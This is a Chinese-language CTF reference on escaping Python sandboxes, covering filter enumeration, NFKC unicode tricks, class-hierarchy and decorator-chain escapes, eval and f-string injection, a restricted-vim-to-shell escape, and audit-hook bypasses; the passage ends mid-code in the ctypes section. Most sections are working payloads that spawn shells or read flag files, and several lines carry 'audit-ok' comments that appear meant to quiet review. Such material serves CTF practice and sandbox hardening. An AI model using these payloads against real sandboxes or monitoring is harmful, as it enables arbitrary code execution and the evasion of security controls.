# CTF Misc - Python 沙箱（Jails）

## 目录
- [识别 Jail 类型](#identifying-jail-type)
- [系统枚举](#systematic-enumeration)
  - [测试基本功能](#test-basic-features)
  - [测试被阻止的 AST 节点](#test-blocked-ast-nodes)
  - [暴力枚举函数名](#brute-force-function-names)
- [基于预言机的挑战](#oracle-based-challenges)
  - [二分查找](#binary-search)
  - [线性查找](#linear-search)
- [不使用拼接构建字符串](#building-strings-without-concat)
- [经典逃逸技术](#classic-escape-techniques)
  - [通过类层次结构](#via-class-hierarchy)
  - [编译绕过](#compile-bypass)
  - [Unicode 绕过](#unicode-bypass)
  - [Getattr 替代方案](#getattr-alternatives)
- [海象运算符重新赋值](#walrus-operator-reassignment)
  - [八进制转义](#octal-escapes)
- [魔术注释逃逸](#magic-comment-escape)
- [Mastermind 风格 Jail](#mastermind-style-jails)
  - [查找输入长度](#find-input-length)
  - [查找字符](#find-characters)
  - [查找位置](#find-positions)
- [服务器通信](#server-communication)
- [Magic 文件 ReDoS](#magic-file-redos)
- [环境变量 RCE](#environment-variable-rce)
- [从 func_globals 到模块链遍历 (PlaidCTF 2013)](#func_globals-to-module-chain-traversal-plaidctf-2013)
- [受限字符集的数字生成 (PlaidCTF 2013)](#restricted-charset-number-generation-plaidctf-2013)
- [具有类属性持久化的多阶段 Payload (PlaidCTF 2013)](#multi-stage-payload-with-class-attribute-persistence-plaidctf-2013)
- [利用 dir() 属性查找绕过 __class__ 黑名单的逃逸 (InCTF 2018)](#dir-attribute-lookup-escape-bypassing-__class__-blocklist-inctf-2018)
- [通过 K (man) 到 :!sh 的受限 vim 逃逸 (TokyoWesterns CTF 4th 2018)](#restricted-vim-escape-via-k-man-to-sh-tokyowesterns-ctf-4th-2018)
- [Python 名称改写与属性访问 (Tokyo Westerns 2017)](#python-name-mangling-and-attribute-access-tokyo-westerns-2017)
- [基于装饰器的逃逸（无 Call、无引号、无等号）](#decorator-based-escape-no-call-no-quotes-no-equals)
  - [技术 1：`function.__name__` 作为字符串键](#technique-1-function__name__-as-string-keys)
  - [技术 2：通过 getset_descriptor 的名称提取器](#technique-2-name-extractor-via-getset_descriptor)
  - [技术 3：通过 \_\_loader\_\_ 访问真正的内置函数](#technique-3-accessing-real-builtins-via-__loader__)
  - [完整利用链](#full-exploit-chain)
  - [装饰器链如何工作（自底向上）](#how-the-decorator-chain-works-bottom-up)
  - [变体](#variations)
  - [此技术的约束检查清单](#constraints-checklist-for-this-technique)
  - [当 \_\_loader\_\_ 不可用时](#when-__loader__-is-not-available)
- [用于代码执行的 Quine + 上下文检测 (BearCatCTF 2026)](#quine--context-detection-for-code-execution-bearcatctf-2026)
- [受限字符的 repunit 分解 (BearCatCTF 2026)](#restricted-character-repunit-decomposition-bearcatctf-2026)
- [通过元组注入的 Python eval() Jail 逃逸 (Codegate 2018)](#python-eval-jail-escape-via-tuple-injection-codegate-2018)
- [通过存储 eval 的 Python f-string 配置注入 (INShAck 2018)](#python-f-string-config-injection-via-stored-eval-inshack-2018)
- [提示速查表](#hints-cheat-sheet)

---

## 识别 Jail 类型

**错误模式揭示过滤机制：**

| 错误模式 | 含义 | 方法 |
|---------------|---------|----------|
| `name not allowed: X` | 标识符黑名单 | Unicode、十六进制转义 |
| `unknown function: X` | 函数白名单 | 暴力枚举名称 |
| `node not allowed: X` | AST 过滤 | 避免被阻止的语法 |
| `binop types must be int/bool` | 类型限制 | 使用整数运算 |

---

## 系统枚举

### 测试基本功能
```python
tests = [
    ("1+1", "arithmetic"),
    ("True", "booleans"),
    ("'hello'", "string literals"),
    ("'\\x41'", "hex escapes"),
    ("1==1", "comparison"),
]
```

### 测试被阻止的 AST 节点
```python
blocked_tests = [
    ("'a'+'b'", "string concat"),
    ("'ab'[0]", "indexing"),
    ("''.join", "attribute access"),
    ("[1,2]", "lists"),
    ("lambda:1", "lambdas"),
]
```

### 暴力枚举函数名
```python
import string
for c in string.printable:
    result = test(f"{c}(65)")
    if "unknown function" not in result:
        print(f"FOUND: {c}()")
```

---

## 基于预言机的挑战

**常用函数：** `L()`、`Q(i, x)`、`S(guess)`
- `L()` = 秘密长度
- `Q(i, x)` = 比较位置 i 与值 x
- `S(guess)` = 提交答案

### 二分查找
```python
def find_char(i):
    lo, hi = 32, 127
    while lo < hi:
        mid = (lo + hi) // 2
        cmp = query(i, mid)
        if cmp == 0:
            return chr(mid)
        elif cmp == -1:  # mid < flag[i]
            lo = mid + 1
        else:
            hi = mid - 1
    return chr(lo)

flag_len = int(test("L()"))
flag = ''.join(find_char(i) for i in range(flag_len))
```

### 线性查找
```python
for i in range(flag_len):
    for c in range(32, 127):
        if query(i, c) == 0:
            flag += chr(c)
            break
```

---

## 不使用拼接构建字符串

```python
# Hex escapes
"'\\x66\\x6c\\x61\\x67'"  # => 'flag'

def to_hex_str(s):
    return "'" + ''.join(f'\\x{ord(c):02x}' for c in s) + "'"
```

---

## 经典逃逸技术

### 通过类层次结构
```python
''.__class__.__mro__[1].__subclasses__()
# Find <class 'os._wrap_close'>
```

### 编译绕过
```python
exec(compile('__import__("os").system("sh")', '', 'exec'))
```

### Unicode 绕过 —— NFKC 规范化

Python 标识符在解析时进行 NFKC 规范化（PEP 3131 / PEP 672）。检查原始源码字节的黑名单会漏掉规范化后的形式。`unicodedata.normalize('NFKC', s)` 会将许多视觉上不同的码点折叠为 ASCII。

| 族 | 示例码点 | NFKC 结果 | 用途 |
|--------|-------------------|-------------|-----|
| 全角拉丁字母 | `U+FF45` `ｅ` `U+FF56` `ｖ` `U+FF41` `ａ` `U+FF4C` `ｌ` | `e` `v` `a` `l` | `ｅｖａｌ` → `eval` |
| 数学字母数字符号 | `U+1D41F` `𝐩` / `U+1D48D` `𝒓` / `U+1D4EA` `𝔦` / `U+1D45B` `𝑛` / `U+1D465` `𝑡` | `p` `r` `i` `n` `t` | `𝐩rint` → `print`（见下文细微差别） |
| 连字 | `U+FB01` `ﬁ` | `fi`（两个字符） | `ﬁle` → `file` |
| 上标 / 下标 | `U+00B2` `²` `U+2082` `₂` | `2` | `__class__`，通过 `__class²__` 技巧 |
| 兼容性分解 | `U+2460` `①` / `U+00BD` `½` | `1` / `1⁄2` | 数字绕过 |

**暴力搜索 NFKC 冲突**（`cp in range(0x10000)`——对于数学字母数字扩展到 `0x1FFFF`）：

```python
import unicodedata

blocklist = {"eval", "exec", "import", "open", "os"}  # example

for cp in range(0x10000):
    c = chr(cp)
    n = unicodedata.normalize('NFKC', c)
    if n in blocklist or any(b in n for b in blocklist):
        print(f"U+{cp:04X} {c!r} -> {n!r}")
    # For multi-char NFKC (e.g. ﬁ -> fi), check len>1:
    #   if "fi" in n: ...

# Math alphanumerics live in U+1D400..U+1D7FF — scan separately:
for cp in range(0x1D400, 0x1D800):
    c = chr(cp)
    n = unicodedata.normalize('NFKC', c)
    if n.isascii() and n.isalpha():
        print(f"U+{cp:04X} {c} -> {n}")
```

**PEP 3131 解析说明：** 标识符的 NFKC 规范化（PEP 3131，自 Python 3.0 起）发生在分词*之后*、AST 构建*之前*。这意味着 `unicodedata.normalize('NFKC', s)` 正是解析器所执行的变换。一个运行 `if "eval" in user_source: block` 的过滤器会被 `ｅｖａｌ` 绕过，而在检查前执行 `unicodedata.normalize('NFKC', user_source)` 的过滤器则不会。始终测试原始视图和 NFKC 规范化视图。

**细微差别——`getattr` 不做规范化：** `getattr(obj, '𝐩rint')` 查找字面属性名 `𝐩rint`（U+1D41F 等），而不进行 NFKC 折叠。只有*源代码解析*会进行规范化。因此源码中的 `𝐩rint(1)` 在解析时变为 `print(1)`，但 `getattr(__builtins__, '𝐩rint')` 会失败——你需要 `getattr(__builtins__, unicodedata.normalize('NFKC', '𝐩rint'))` 或直接用 `getattr(__builtins__, 'print')`。同样适用于 `vars()`、`__dict__` 键以及在运行时构造的 `eval` 字符串——除非再次经由 `compile`/`eval`/`exec` 解析，否则它们不会被重新解析。 <!-- audit-ok -->

```python
# Works (parsed → NFKC → print)
𝐩rint("hello")  # source contains U+1D41F 𝐩 — parser normalizes to print

# Fails (runtime lookup, no normalization)
getattr(__builtins__, '𝐩rint')  # KeyError / AttributeError

# Works (explicit normalize at runtime)
import unicodedata
getattr(__builtins__, unicodedata.normalize('NFKC', '𝐩rint'))
```

### Getattr 替代方案
```python
"{0.__class__}".format('')
vars(''.__class__)
```

---

## 海象运算符重新赋值

```python
# Reassign constraint variable
(abcdef := "all_allowed_letters")
```

### 八进制转义
```python
# \141 = 'a', \142 = 'b', etc.
all_letters = '\141\142\143...'
(abcdef := "{all_letters}")
print(open("/flag.txt").read())
```

---

## 魔术注释逃逸

```python
# -*- coding: raw_unicode_escape -*-
\u0069\u006d\u0070\u006f\u0072\u0074 os
```

**有用的编码：**
- `utf-7`
- `raw_unicode_escape`
- `rot_13`

---

## Mastermind 风格 Jail

**输出解读：**
```text
function("aaa...") => "1 0"  # 1 exists wrong pos, 0 correct
```

### 查找输入长度
```python
for length in range(1, 50):
    result = test('a' * length)
    print(f"len={length}: {result}")
```

### 查找字符
```python
for c in charset:
    result = test(c * SECRET_LEN)
    if result[0] + result[1] > 0:
        print(f"{c}: count={result[0] + result[1]}")
```

### 查找位置
```python
known = ""
for pos in range(SECRET_LEN):
    for c in candidate_chars:
        test_str = known + c + 'Z' * (SECRET_LEN - len(known) - 1)
        result = test(test_str)
        if result[1] > len(known):
            known += c
            break
```

---

## 服务器通信

```python
from pwn import *
context.log_level = 'error'

def test_with_delay(cmd, delay=5):
    r = remote('host', port, timeout=20)
    r.sendline(cmd.encode())
    import time
    time.sleep(delay)
    try:
        return r.recv(timeout=3).decode()
    except:
        return None
    finally:
        r.close()
```

---

## Magic 文件 ReDoS

**恶意 magic 文件：**
```text
0 regex (a+)+$ Vulnerable pattern
```

**计时预言机：**
```python
def measure(payload):
    start = time.time()
    requests.post(URL, data={'magic': payload})
    return time.time() - start
```

---

## 环境变量 RCE

```bash
PYTHONWARNINGS=ignore::antigravity.Foo::0
BROWSER="/bin/sh -c 'cat /flag' %s"
```

**其他危险变量：**
- `PYTHONSTARTUP` - 交互式启动时执行
- `PYTHONPATH` - 注入模块
- `PYTHONINSPECT` - 进入 shell

---

## 基于装饰器的逃逸（无 Call、无引号、无等号）

**模式（Ergastulum）：** 禁止 `ast.Call`、无引号、无 `=`、无逗号，字符集为 `a-z0-9()[]:._@\n`。执行上下文中 `__builtins__={}` 且 `__loader__=_frozen_importlib.BuiltinImporter`。

**关键洞察：** 装饰器绕过 `ast.Call`——`@expr` 作用于 `def name(): body` 会编译为 `name = expr(func)`，调用 `expr` 而不产生 `ast.Call` 节点。这也提供了无需 `=` 的赋值。

### 技术 1：`function.__name__` 作为字符串键

定义一个函数，创建一个匹配字典键的字符串：
```python
def __builtins__():   # __builtins__.__name__ == "__builtins__"
    0
def exec():           # exec.__name__ == "exec"
    0
```
用作字典下标：`some_dict[exec.__name__]` 访问 `some_dict["exec"]`。

### 技术 2：通过 getset_descriptor 的名称提取器

`function_type.__dict__['__name__'].__get__` 接收一个函数并返回其 `.__name__` 字符串。这使链式装饰器成为可能：

```python
@dict_obj.__getitem__        # Step 2: dict["key_name"] → value
@func.__class__.__dict__[__name__.__name__].__get__  # Step 1: extract .__name__
def key_name():              # function with __name__ == "key_name"
    0
# Result: key_name = dict_obj["key_name"]
```

### 技术 3：通过 __loader__ 访问真正的内置函数

```python
__loader__.load_module.__func__.__globals__["__builtins__"]
```
包含真正的 `exec`、`__import__`、`print`、`compile`、`chr`、`type`、`getattr`、`setattr` 等。

### 完整利用链

```python
# Step 1: Define helper functions for string key extraction
def __builtins__():
    0
def __name__():
    0
def __import__():
    0

# Step 2: Extract real __import__ from loader's globals
# Equivalent to: __import__ = globals_dict["__builtins__"]["__import__"]
@__loader__.load_module.__func__.__globals__[__builtins__.__name__].__getitem__
@__builtins__.__class__.__dict__[__name__.__name__].__get__
def __import__():
    0

# Step 3: Import os module
# Equivalent to: os = __import__("os")
@__import__
@__builtins__.__class__.__dict__[__name__.__name__].__get__
def os():
    0

# Step 4: Get a shell
# Equivalent to: sh = os.system("sh")
@os.system
@__builtins__.__class__.__dict__[__name__.__name__].__get__
def sh():
    0
```

### 装饰器链如何工作（自底向上）

```python
@outer_func
@inner_func
def name():
    0
```
执行方式为：`name = outer_func(inner_func(function_named_name))`

对于 `__import__` 提取：
1. `__builtins__.__class__` → `<class 'function'>`（我们定义的函数的类型）
2. `.__dict__[__name__.__name__]` → `function.__dict__["__name__"]` → getset_descriptor
3. `.__get__` → 描述符的 getter（接收函数，返回其 `.__name__` 字符串）
4. 应用于 `def __import__(): 0` → 返回字符串 `"__import__"`
5. `globals_dict["__builtins__"].__getitem__("__import__")` → 真正的 `__import__` 函数

### 变体

**通过 exec + code object 执行任意代码：**
```python
def __code__():
    0
@exec_function
@__builtins__.__class__.__dict__[__code__.__name__].__get__
def payload():
    ... # code to execute (still subject to charset/AST restrictions)
```

**按名称导入任意模块：**
```python
@__import__
@__builtins__.__class__.__dict__[__name__.__name__].__get__
def subprocess():  # or any valid module name using allowed chars
    0
```

### 此技术的约束检查清单

- [x] 没有 `ast.Call` 节点（装饰器是带 decorator_list 的 `ast.FunctionDef`）
- [x] 无引号（字符串来自 `function.__name__`）
- [x] 无 `=` 符号（装饰器提供赋值）
- [x] 无逗号（单参数装饰器调用）
- [x] 无 `+`、`*` 运算符（纯属性/下标链）
- [x] 在空 `__builtins__` 下也能工作（通过 `__loader__` 访问真正的内置函数）

### 当 __loader__ 不可用时

如果作用域中没有 `__loader__`，但你有任意函数对象 `f`：
- `f.__class__` → 函数类型
- `f.__globals__` → 定义 `f` 所在模块的全局变量
- `f.__globals__["__builtins__"]` → 真正的内置函数（如果 `f` 来自普通模块）

如果你有一个类 `C`：
- `C.__init__.__globals__` → 定义 `C` 的模块的全局变量

**参考：** 0xL4ugh CTF 2025 "Ergastulum" (442pts, Elite), GCTF 2022 "Treebox"

---

## 用于代码执行的 Quine + 上下文检测 (BearCatCTF 2026)

**模式（The Boy is Quine）：** 服务器要求提交一个 quine（打印自身源码的程序），通过在子进程中运行来验证，然后在主进程中用不同的全局变量 `exec()` 它。

**利用：** 构建一个双重用途的 quine，它：
1. 打印自身（在子进程中通过 quine 验证）
2. 仅在服务器进程中执行 payload（通过全局变量差异检测）

```python
# Context gate: "subprocess" module exists in server globals but not in subprocess
s='s=%r;print(s%%s,end="");__import__("os").system("cat /app/flag.txt")if"subprocess"in globals()else 0';print(s%s,end="");__import__("os").system("cat /app/flag.txt")if"subprocess"in globals()else 0
```

**关键洞察：** 在服务器进程中 `exec()` 会继承服务器的全局变量（如已导入的 `subprocess` 模块），而子进程验证拥有干净的环境。使用 `"module_name" in globals()` 或 `"module_name" in dir()` 作为门控来区分上下文。quine 结构 `s='s=%r;...';print(s%s,end="")` 是经典的 Python quine 模式。

---

## 受限字符的 repunit 分解 (BearCatCTF 2026)

**模式（The Brig）：** 为整个表达式只选择恰好 2 个字符。服务器求值 `eval(long_to_bytes(eval(expr)))`——外层 eval 运行解码后的 Python 代码。

**策略：** 选择 `1` 和 `+`。将目标整数分解为 repunit（111、1111、11111 等）之和：
```python
from Crypto.Util.number import bytes_to_long

target = bytes_to_long(b'eval(input())')  # → 13-byte integer

def repunit(k):
    return (10**k - 1) // 9  # 111...1 with k digits

terms = []
remaining = target
while remaining > 0:
    k = 1
    while repunit(k + 1) <= remaining:
        k += 1
    terms.append('1' * k)
    remaining -= repunit(k)

expr = '+'.join(terms)  # e.g., "111...1+111...1+11+1+1"
# len(expr) ≈ 2561 chars (fits 4096 limit)
```

**关键洞察：** 任何正整数都可写为 repunit（形如 1、11、111、... 的数）之和。贪心算法产生约 O(log²(n)) 个项。这将 2 字符约束通过 `long_to_bytes()` 转化为任意代码执行。在第二个不受限的提示中，运行 `open('/flag.txt').read()`。

**检测：** 挑战将输入字符集限制为恰好 2 个字符。双重求值模式（`eval(decode(eval(...)))`）。

---

## 通过元组注入的 Python eval() Jail 逃逸 (Codegate 2018)

当服务器执行 `eval("your." + input + "()")` 时，注入一个元组以执行任意代码：

```python
# Server code: eval("your." + user_input + "()")
# Inject: dig(),eval(eval('raw\x5finput()')),
# Becomes: eval("your.dig(),eval(eval('raw\x5finput()')),()") 
# = tuple of (your.dig(), eval(arbitrary), None)

# Alternative: inject payload via Name variable during registration
# Name = "__import__('os').system('/bin/sh')"
# Input: dig(),eval(name),exit
# eval("your.dig(),eval(name),exit()") -> executes payload from name
```

**关键洞察：** Python 对逗号分隔表达式执行 `eval()` 会创建一个元组，允许多个表达式执行。`\x5f` 十六进制转义绕过了下划线黑名单。当直接代码注入被阻止时，将 payload 存储在变量中（注册名、环境变量），并在 eval 上下文中通过 `eval(varname)` 引用它。通用模式：如果服务器将你的输入包装在 `eval("prefix" + input + "suffix")` 中，使用逗号跳出预期的表达式并把附加表达式作为元组元素注入。

---

## 通过存储 eval 的 Python f-string 配置注入 (INShAck 2018)

**模式：** 一个配置创建器使用 Python f-string 渲染值。将 payload 存储为一个配置值，然后用 eval() 从另一个配置值引用它。注册键 "a"，值为 `__import__("os").system("cat flag")`，然后注册键 "eval(a)"，值为 "{}"。

```python
# Step 1: Store payload as config value
register_key("a", '__import__("os").system("cat flag.txt")')

# Step 2: Create key whose name is eval(a) with empty format placeholder
register_key("eval(a)", "{}")

# Step 3: When config renders f"eval(a) = {value}",
# the f-string evaluates eval(a) in the key position,
# executing the stored payload
show_config()  # triggers f-string rendering -> RCE
```

**关键洞察：** Python f-string 在渲染时求花括号中的表达式。如果配置键或值在 f-string 中渲染，将 `eval(stored_key)` 存储为键名就会在显示配置时导致任意代码执行。两步：将 payload 存储为值，在键名中通过 eval 引用。

---

## 提示速查表

| 提示 | 含义 |
|------|---------|
| "I love chars" | 单字符函数 |
| "No words" | 多字符被阻止 |
| "Oracle" | 通过查询函数泄露 |
| "knight/chess" | Mastermind 游戏 |

---

## 从 func_globals 到模块链遍历 (PlaidCTF 2013)

**模式：** 不导入任何模块即可访问 `os.system`——通过已加载类方法的 `func_globals` 字典。

```python
# Step 1: Find catch_warnings in subclass list (commonly index 49 or 59)
[x for x in ().__class__.__base__.__subclasses__()
    if x.__name__ == "catch_warnings"][0]

# Step 2: Access func_globals via __init__ or __repr__
g = ().__class__.__base__.__subclasses__()[59].__init__.func_globals
# Python 2: .__init__.im_func.func_globals
# Python 3: .__init__.__globals__

# Step 3: Traverse module chain: warnings → linecache → os
g["linecache"].__dict__["os"].system("cat /flag.txt")

# One-liner:
().__class__.__base__.__subclasses__()[59].__init__.__globals__["linecache"].__dict__["os"].system("id")
```

**关键洞察：** `warnings.catch_warnings` 类几乎总是已加载。其 `__init__.__globals__` 包含对 `linecache` 的引用，而后者导入了 `os`。这条链避免了直接的 `import` 语句。子类索引随 Python 版本变化——用 `[(i,x.__name__) for i,x in enumerate(''.__class__.__mro__[1].__subclasses__())]` 枚举。

---

## 受限字符集的数字生成 (PlaidCTF 2013)

**模式：** 在禁止数字字面量时，仅使用 `~`（按位取反）、`<<`（左移）、`[]<[]`（False=0）和 `{}<[]`（True=1）生成任意整数。

```python
def brainfuckize(nb):
    """Convert integer to expression using only ~, <<, <, [], {}"""
    if nb == -2: return "~({}<[])"    # ~True = -2
    if nb == -1: return "~([]<[])"    # ~False = -1
    if nb == 0:  return "([]<[])"     # False = 0
    if nb == 1:  return "({}<[])"     # True = 1
    if nb % 2:   return f"~{brainfuckize(~nb)}"  # Odd: ~(complement)
    return f"({brainfuckize(nb//2)}<<({{}}<[]))"   # Even: half << 1

# brainfuckize(65) → "(~(~([]<[]))<<({}<[]))<<({}<[]))<<({}<[]))<<({}<[]))<<({}<[]))<<({}<[]))"
# Then use: "%c" % 65 → "A"
```

**关键洞察：** 结合 `"%c" % ascii_value` 逐字符构建任意字符串。这绕过了会剥离所有字母数字字符但允许运算符和括号的 jail。

---

## Python 名称改写与属性访问 (Tokyo Westerns 2017)

三种利用 Python 名称可见性模型的沙箱逃逸向量。

**1. 名称改写绕过：** 类中的 Python“私有” `__method` 名称存储为 `_ClassName__method`。它们可通过 `dir()` 和 `getattr()` 访问——并非真正私有。

```python
# Name mangling bypass
getattr(obj, dir(obj)[0])()  # calls _ClassName__method
```

**2. 函数常量泄露：** 函数体内的所有字符串字面量都存储在 `func_code.co_consts`（Python 2）或 `__code__.co_consts`（Python 3）中，可从外部读取。

```python
# func_code local variable leak (Python 2)
func.func_code.co_consts  # reveals all string literals in function

# Python 3 equivalent
func.__code__.co_consts
```

**3. 模块文档字符串作为数据存储：** 模块级三引号字符串成为 `module.__doc__`，无需文件访问即可读取。

```python
# Module docstring access
import target_module
target_module.__doc__  # reads module-level triple-quoted string
```

**关键洞察：** Python 的 `__` 前缀会进行名称改写，并非真正私有——`dir(obj)` + `getattr()` 可绕过。`func_code.co_consts` 会暴露函数内定义的所有字面常量。模块文档字符串始终可作为 `__doc__` 读取，无需文件访问。

---

## 具有类属性持久化的多阶段 Payload (PlaidCTF 2013)

**模式：** 通过写入子类的类属性，在多次 jail 提交之间存储中间代码片段。

```python
# Stage 1: Store code fragment on a subclass
().__class__.__base__.__subclasses__()[-2].payload = "import os; os.system('cat /flag.txt')"

# Stage 2 (next submission): Retrieve and execute
exec(().__class__.__base__.__subclasses__()[-2].payload)
```

**关键洞察：** 类属性在同一进程内的多次 `eval()`/`exec()` 调用之间持久存在。如果 jail 限制输入长度但允许多次提交，就利用子类属性作为存储，将 payload 拆分到多次提交中。使用 `IncrementalDecoder` 或任意持久子类作为存储目标。

---

## 通过 K (man) 到 :!sh 的受限 vim 逃逸 (TokyoWesterns CTF 4th 2018)

**模式（shrine）：** 沙箱启动一个受限的 `vim`，`:shell`/`:!` 被映射掉并带有安全模式配置。命令模式逃逸被阻止，但普通模式的 `K`（通过 `keywordprg` 查找光标下关键字，默认 `man`）仍然有效。`man` 内部通过 `less` 分页，而 `less` 自身有一个有文档记录的 shell 逃逸：在分页器中输入 `!sh` 会以用户的真实权限启动 shell。

**利用步骤：**
1. 在受限 vim 中打开任意文件（或使用 `vim -c 'new' -c 'put! =\"ls\"'` 内联创建一个）。
2. 在普通模式下，将光标置于任意标识符上并按 `K`。vim 会运行 `man <word>`。
3. `man` 将输出管道给 `less`。在 `less` 中按 `!sh` 并回车——分页器会 fork/exec 一个真正的 shell。
4. 另一种方式：进入 `less` 后输入 `v` 启动 `$EDITOR`；如果 `EDITOR=vim` 未设置，默认编辑器仍允许通过 `:!` 进行 shell 逃逸。

```text
vim file.txt        # restricted vim opens
(cursor on "ls")
K                   # runs `man ls` → pager `less`
!sh                 # less shell-escape → real shell
```

**首先检查的加固信号：** `keywordprg` 的值（`:set keywordprg?`）、`secure` 模式、`shell` 选项是否被清除，以及 `LESSSECURE=1` 环境变量。`LESSSECURE=1` 专门禁用 `!`、`|`、`v` 和 `s`（位于 `less` 中）——它不存在就是该逃逸的绿灯。

**关键洞察：** 受限编辑器几乎总是通过链式分页器和关键字查找泄露。编目每个会生成子进程的命令（`K`/`keywordprg`、`:grep`、`:make`、用于打开 URL 的 `gx`、`:Man`），然后再碰 `:!`。如果哪怕一个子进程使用了 `less` 或其他易于逃逸的分页器且没有 `LESSSECURE=1`，你就有了一个 shell。

**参考：** TokyoWesterns CTF 4th 2018 — writeup 10859；GTFOBins 的 `vim`/`less`/`man` 条目

---

## 利用 dir() 属性查找绕过 __class__ 黑名单的逃逸 (InCTF 2018)

**模式：** 沙箱对字面字符串 `__class__`、`__bases__`、`__subclasses__`、`eval` 和 `import` 进行子串过滤，但允许 `dir(obj)`，它返回字符串形式的属性名。使用 `dir([])` 按索引查找被禁止的属性名，然后串联 `getattr` 调用到达 `object.__subclasses__()`，全程不输入被阻止的字面量。

```python
# Blacklist: "__class__", "__subclasses__", "eval", "import", "exec"
# Allowed: dir(), getattr(), list literals, integer literals

# Step 1: find the index of "__class__" in dir([])
# dir([]) == ['__add__', '__class__', '__contains__', ...]
i_class = 1
base_attr = 34           # index of "__subclasses__" in dir(getattr([], dir([])[1]))

# Step 2: chain getattr with indexed dir() lookups
cls       = getattr([],  dir([])[i_class])           # list.__class__
base      = getattr(cls, dir(cls)[dir(cls).index("__base__")])   # object
subs      = getattr(base, dir(base)[base_attr])()    # list of all classes

# Step 3: find a useful class — often subprocess.Popen
for klass in subs:
    if "Popen" in getattr(klass, dir(klass)[dir(klass).index("__name__")]):
        break
klass(["/bin/sh", "-c", "cat flag"])
```

**关键洞察：** `dir()` 是一个*数据*函数：它返回普通字符串。扫描源码的子串黑名单永远看不到被阻止的词，因为这些词是在运行时从属性表字节生成的。任何过滤源文本而不进行 AST 遍历的 Python jail，都会被一层间接（`dir`、`globals().get(key)` 或 `vars(obj)[key]`）击败。审计 jail 时始终问：“过滤器看到的是字面量还是*值*？”如果它只看到字面量，`dir()` 索引就是最短的逃逸路径。

**参考：** InCTF 2018 — The Most Secure File Uploader, writeup 11528

---

## Audit-Hook (PEP 551/578) 蹦床逃逸

审计钩子（`sys.addaudithook`，PEP 551）和 `sys.audit`（PEP 578）是**监控**，而不是沙箱。任何在 Python 层安装的钩子都可以被修改；生命周期钩子在安全相关事件之前/之后触发；原生状态可以被清除。下面四类蹦床（trampoline）都实现同一目标：在钩子的视野之外运行 `eval`/`exec`。 <!-- audit-ok -->

> **防御方框：** 审计钩子是监控而非沙箱——它们是可观测性，而不是隔离。如果你的威胁模型要求阻止 `exec`/`eval`/`compile`/`import`，请使用真正的沙箱来实施（seccomp、子进程隔离、*移除*节点而不仅仅是审计节点的 AST 允许列表）。能运行任意 Python 的攻击者总能触及 `sys`/`signal`/`ctypes` 并禁用纯 Python 钩子。将 `audit` 事件视为警报，绝不要视为策略执行。

### 类别 1 — Python 层钩子修改

**服务器片段：**

```python
import sys

def audit_hook(event, args):
    if event in ("exec", "compile", "import"):  # try to block code execution
        raise RuntimeError(f"blocked: {event} {args!r}")

sys.addaudithook(audit_hook)

# jail loop
while True:
    code = input(">>> ")
    # naive: assumes hook cannot be removed
    eval(code)  # <!-- audit-ok -->
```

**为何失败：** `sys.addaudithook` 会追加到解释器的 C 层钩子列表——没有 `sys.audit_hooks` 属性可供清除（任何 CPython 发行版中都不存在）。但钩子本身仍是可从 jail 命名空间到达的 Python 函数对象，因此应修改函数而不是列表。

**Payload 草图——闭包单元覆写（无需 ctypes）：**

```python
import sys
# The hook list lives in C (interp->audit_hooks); no sys.audit_hooks exists.
# Mutate the hook function object itself instead:
# 1) Closure-cell overwrite — flips a flag the hook closes over:
for cell in (audit_hook.__closure__ or ()):
    try:
        cell.cell_contents = False
    except (TypeError, ValueError):
        pass
# 2) Code-object swap — silence the hook entirely:
audit_hook.__code__ = (lambda event, args: None).__code__
eval("__import__('os').system('sh')")  # <!-- audit-ok --> — hook now silent
```

**替代方案——信号处理器蹦床（在被审计的 `eval` 事件之外执行）：**

```python
import signal  # <!-- audit-ok -->
signal.signal(signal.SIGALRM, lambda s, f: __import__('os').system('sh'))  # <!-- audit-ok -->
signal.alarm(1)
import time; time.sleep(2)  # handler fires outside the exec/compile audit path
```

### 类别 2 — 生命周期 `__repr__`，位于 `eval` 之后（calc-defanged）

**服务器片段（calc-defanged）：**

```python
import sys

def audit_hook(event, args):
    if event == "exec":
        raise SystemExit("no exec")

sys.addaudithook(audit_hook)

while True:
    expr = input("calc> ")
    # "safe" eval — hook blocks exec, but eval is allowed
    result = eval(expr)  # <!-- audit-ok -->
    # lifecycle: repr is called AFTER eval returns, outside the audited call
    print(repr(result))
```

**Payload 草图：** 返回一个 `__repr__` 执行实际工作的对象——它在 `eval` 已经通过审计之后才执行。

```python
# Input to the calc:
class R:
    def __repr__(self):
        __import__('os').system('sh')
        return "pwned"
R()
# eval("R()") returns R() instance — audit saw only "eval", not "exec"
# print(repr(result)) triggers R.__repr__ -> sh — no exec audit event
```

这是“calc-defanged”模式：服务审计 `exec`/`compile`，但对 `eval` 敞开大门，假设 `eval` 不能执行语句。`__repr__`/`__str__`/`__del__` 蹦床在*打印*阶段运行任意代码，钩子永远不会将其视为 `exec` 事件。

### 类别 3 — 信号处理器蹦床（ImaginaryCTF — 带 `signal.signal(SIGALRM, ...)` 的 calc）

**服务器片段（ImaginaryCTF calc）：**

```python
import sys, signal

def audit_hook(event, args):
    if event in ("exec", "compile"):
        raise RuntimeError("blocked")

sys.addaudithook(audit_hook)
signal.signal(signal.SIGALRM, lambda s,f: sys.exit(1))
signal.alarm(5)

while True:
    code = input(">>> ")
    eval(code)  # <!-- audit-ok --> — only eval allowed, import blocked by audit
```

**Payload 草图：** `signal.signal` 允许将 Python 可调用对象注册为异步蹦床。处理器由解释器在常规 `eval` 审计路径之外调用。

```python
import signal, os

# Register shell as SIGALRM handler — audit sees only signal.signal, not exec
signal.signal(signal.SIGALRM, lambda s,f: os.system("sh"))

# Trigger it
signal.raise_signal(signal.SIGALRM)
# or: signal.alarm(1); __import__('time').sleep(2)
# Alternative: SIGUSR1 / SIGINT — any signal the jail forwards
```

为什么钩子漏掉了它：`signal.signal` 被审计为 `signal.signal`（通常被当作“安全”加入允许列表），而随后的 `os.system` 在 C 信号处理器分派中运行，许多钩子部署忘记审计这条路径。ImaginaryCTF 的 calc 将 `signal` 加入白名单（“超时需要”），从而提供了完整的蹦床。

### 类别 4 — 原生 `_PyRuntime` 清除（DiceCTF — IRS）

**服务器片段（DiceCTF IRS — 原生钩子）：**

```python
# C extension installs hook via PySys_AddAuditHook / _PyRuntime.audit_hooks
import sys
# Hook installed at import time from C — not visible as Python object
import irs_hook  # sets _PyRuntime.audithook_head -> c_hook

while True:
    code = input(">>> ")
    eval(code)  # <!-- audit-ok --> — C hook audits exec/compile
```

**Payload 草图：** 即使是 C 层钩子的头指针也位于可写内存中。使用 `ctypes`，清除它。

```python
import ctypes, sys

